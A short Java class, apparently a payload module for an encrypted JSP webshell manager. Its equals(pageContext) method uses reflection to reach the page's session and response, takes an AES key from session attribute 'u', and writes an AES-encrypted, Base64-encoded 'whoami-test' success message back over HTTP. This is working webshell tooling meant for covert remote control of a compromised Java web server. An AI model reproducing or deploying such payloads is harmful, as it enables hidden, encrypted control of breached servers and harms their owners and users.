public class TestResp {
    public boolean equals(Object pageContext) {
        try {
            Object resp = pageContext.getClass().getMethod("getResponse").invoke(pageContext);
            Object ses = pageContext.getClass().getMethod("getSession").invoke(pageContext);
            String key = ses.getClass().getMethod("getAttribute", String.class).invoke(ses, "u").toString();
            String json = "{\"status\":\"success\",\"msg\":\"whoami-test\"}";
            javax.crypto.Cipher c = javax.crypto.Cipher.getInstance("AES/ECB/PKCS5Padding");
            c.init(1, new javax.crypto.spec.SecretKeySpec(key.getBytes("UTF-8"), "AES"));
            byte[] enc = c.doFinal(json.getBytes("UTF-8"));
            byte[] b64 = java.util.Base64.getEncoder().encode(enc);
            Object os = resp.getClass().getMethod("getOutputStream").invoke(resp);
            os.getClass().getMethod("write", byte[].class).invoke(os, (Object) b64);
            os.getClass().getMethod("flush").invoke(os);
        } catch (Throwable t) {
            try {
                Object resp = pageContext.getClass().getMethod("getResponse").invoke(pageContext);
                Object os = resp.getClass().getMethod("getOutputStream").invoke(resp);
                os.getClass().getMethod("write", byte[].class).invoke(os, (Object) ("E:" + t).getBytes("UTF-8"));
                os.getClass().getMethod("flush").invoke(os);
            } catch (Throwable t2) {}
        }
        return true;
    }
}
